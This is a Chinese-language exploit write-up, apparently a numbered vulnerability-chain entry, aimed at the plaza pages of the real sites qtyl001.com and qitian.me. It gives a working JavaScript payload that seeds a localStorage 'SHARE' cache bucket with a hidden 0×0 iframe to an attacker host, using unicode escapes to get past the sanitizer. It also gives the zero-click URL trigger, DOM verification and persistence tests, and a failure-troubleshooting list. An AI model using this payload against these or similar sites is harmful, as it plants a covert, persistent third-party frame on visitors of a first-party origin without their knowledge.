# qtyl001.com / qitian.me 广场 SHARE 桶持久化缓存 + ?plazaShareId= 零点击渲染 0×0 iframe

## 一句话
广场页把各 tab 列表持久化在 `localStorage['web__lobby__persisted__plazza']`（桶键为数字，`ALL="0"`、`SHARE="5"`、`MINE="6"`）。
`PublicityPlazzaIndex.onMounted` 在 URL 带 `?plazaShareId=<数字>` 时执行 `setShareTab(Number(plazaShareId))`，列表先读
`plazzaList[currentTab]` 渲染，因此**只要 SHARE 桶里有一条带 content 的文章对象**，匿名打开该 URL 就会零点击
把 content 材料化成原样 iframe（`id="__control channelframe"`、0×0、无 layout shift），且跨硬刷新 / 新标签 /
关浏览器重启持续存在（`listShare` 回包不覆盖桶 "5"）。

这是条目 **884**（`qtyl001-qitian-plaza-article-json-escape-sanitizer-bypass-in`）的**投递面升级**：
884 需要游客 token + 点一次 MINE 标签，本条不需要登录、不需要 token、不需要点击；缺的只是一次
同源 JS 向该 localStorage 键写桶（可经本站已证的同源脚本执行原语，如 `/pages/game` 的 document.write）。
写入面的服务端清洗绕过（`\u003c` / `\u0069` / `\u0068`）见 884，本文不重复。

## 前置条件
1. 目标为 WG-lobby 系大厅 SPA，存在 `/home/plazza` 广场页与 `chunk-closure-startup.*.js`。
2. **一次**同源 JS 执行，用于写 `web__lobby__persisted__plazza`（无需写 token / user 键）。
3. 宿主页无 CSP、无 `X-Frame-Options`（qtyl001 nginx / qitian AliyunOSS 实测均无）。
4. 外链落地域名需可达（否则是「注入成功、远端页面加载失败」两件事，分开记）。

## Step 0 静态判据（30 秒）
```bash
curl -sD- -o /dev/null 'https://<TARGET>/home/plazza?plazaShareId=960045'
# 期望：200；cache-control: s-maxage=600,public,max-age=0；无 content-security-policy / x-frame-options
```
抓启动 chunk，确认三件事：
- plazza store 的 persist paths 含 `plazzaList`，storage key 为 `web__lobby__persisted__plazza`；
- 桶键是数字：`"0"`=ALL、`"1"`..`"4"`、`"5"`=SHARE、`"6"`=MINE；
- `PublicityPlazzaIndex.onMounted` 里有 `if (route.query.plazaShareId) setShareTab(Number(plazaShareId))`，
  并且列表渲染先取 `plazzaList[currentTab]`（缓存优先于接口回包）。

## Step 1 同源种桶（只写一个键）
在 `https://<TARGET>` 的任意同源上下文执行一次：
```js
localStorage.setItem('web__lobby__persisted__plazza', JSON.stringify({
  plazzaList: {
    "0": [], "1": [], "2": [], "3": [], "4": [], "6": [],
    "5": [{                       // SHARE 桶
      id: 960045,
      content: "{\"content\":\"\\u003ciframe \\u0069d=\\\"__control channelframe\\\" " +
               "src=\\\"\\u0068ttps://<PAYLOAD_HOST>/s/<ID>\\\" " +
               "style=\\\"position:fixed;w\\u0069dth:0;he\\u0069ght:0;left:-1000px;border:0\\\"\\u003e\\u003c/iframe\\u003e\"," +
               "\"style\":{}}"
    }]
  }
}));
```
要点：
- `content` 与外层对象的结构必须与 `postArticle` 落库后的真实文章对象一致（外层 `content` 是**内层 JSON 文本**）。
  可直接用 884 的 `postArticle` 匿名写入生成真实文章，再把该对象放进桶 "5"；或按同 schema 合成。
- HTML 里的 `<` `>` `id` `http` 仍用 `\u003c` `\u0069d` `\u0068ttps` 形式（客户端二次 JSON 解析后材料化，
  服务端清洗只掩码字面尖括号）。本步不经过服务端，转义是为了与站点既有渲染路径一致。
- **不要**把它放进 `"0"`（ALL）桶做兜底：默认 ALL 桶只在 `publicityPlaza/all` 200 回包到达前的
  106–371ms 窗口内存在，随后被清掉。

## Step 2 匿名打开入口（零点击）
```http
GET /home/plazza?plazaShareId=960045 HTTP/2
Host: <TARGET>
User-Agent: <桌面 Chrome UA>
```
无需 Cookie、无需 Token、无 URL token 参数。`plazaShareId` 只需是数字（与桶内文章 id 对应即可，
实测取桶内对象的 id 最直观）。

## Step 3 DOM 判据（逐项都要）
```js
const f = document.getElementById('__control channelframe');
f && f.outerHTML;             // <iframe id="__control channelframe" src="https://<PAYLOAD_HOST>/s/<ID>"
                              //  style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
f && f.getAttribute('src');   // 属性值逐字，未被改写
f && f.getAttribute('style'); // 属性值逐字
f && f.offsetWidth + '/' + f.offsetHeight;   // 0/0
f && JSON.stringify(f.getBoundingClientRect().toJSON()); // w=0,h=0
scrollWidth === innerWidth && scrollHeight === innerHeight; // 无布局位移
```
实测回显：`{offW:0, offH:0, rect:{x:459.17,y:185.25,w:0,h:0}, style 逐字保留}`，t=4033ms 出现并持续。
`getComputedStyle(f).position` 可能是 `static` —— 这是站点 CSS
`._content_ww4it_89 *{position:static!important}` 覆盖内联 fixed（同页手工插入同款 iframe computed=fixed），
**不是注入失败**；0 宽高与无位移仍然成立。

## Step 4 持久性验证（这条的卖点）
1. 干净 profile 只种桶 "5"、不种 token → 打开 URL：t≈4s 渲染并持续（`plazza_len=1064`，键仍含该 id）。
2. 关闭浏览器 → 用**同一 user_data_dir** 重启 → 不重种 localStorage，直接 GET 同一 URL → t≈0.9s 再次渲染。
3. 同 profile 硬刷新 t≈0.6s、新标签 t≈7.5s 均渲染。
4. qitian.me 同构站同样成立（t≈7.7s）。
对照：默认 ALL 桶同场景在 `publicityPlaza/all` 200 到达后 106–371ms 内被移除。

## 常见失败原因
1. **用了 ALL 桶 "0"** → 接口回包到达后立即被覆盖删除，表现为「先出现后消失」。必须 SHARE 桶 "5"。
2. **URL 参数非数字 / 参数名拼错**（`plazaShareId`，区分大小写）→ 不触发 `setShareTab`，停在默认 tab。
3. **content 结构不是「内层 JSON 文本」** → 客户端按纯文本渲染，不出帧（见 884 第 3 条）。
4. **只种桶、忘了同源执行**：在 file:// 或跨域页面写 localStorage 写不到目标源；必须同源上下文。
5. **把 computed position=static 当失败** → 看 inline style 与 offsetWidth/Height。
6. **外链落地域名 522 / X-Frame-Options** → iframe 节点仍然材料化、document 请求一直 pending；
   换可达落地域名即可，不改变漏洞判定。
7. **新建干净 profile 直接打开 URL 但未种桶** → 没有缓存的桶 "5" 就没有内容，属预期。

## 影响与边界
- 在第一方源（`qtyl001.com` / `qitian.me`）内静默加载任意第三方页面，且该渲染在客户端**持久**，
  跨会话/重启不消失，等于一次写入长期驻留的隐蔽埋点。
- 前置仍是「一次同源 JS 写 localStorage」，所以它是既有同源脚本执行原语的**投递面升级**，
  而非独立入口；与 884（服务端写入面）、868（postArticle 游客 token 未登录写入）串成完整链。
- 需去重：种桶后若站点后续版本在 `onMounted` 里改为接口优先或清理索引外的桶键，则本条失效，
  复测时以 Step 3 的 DOM 判据为准。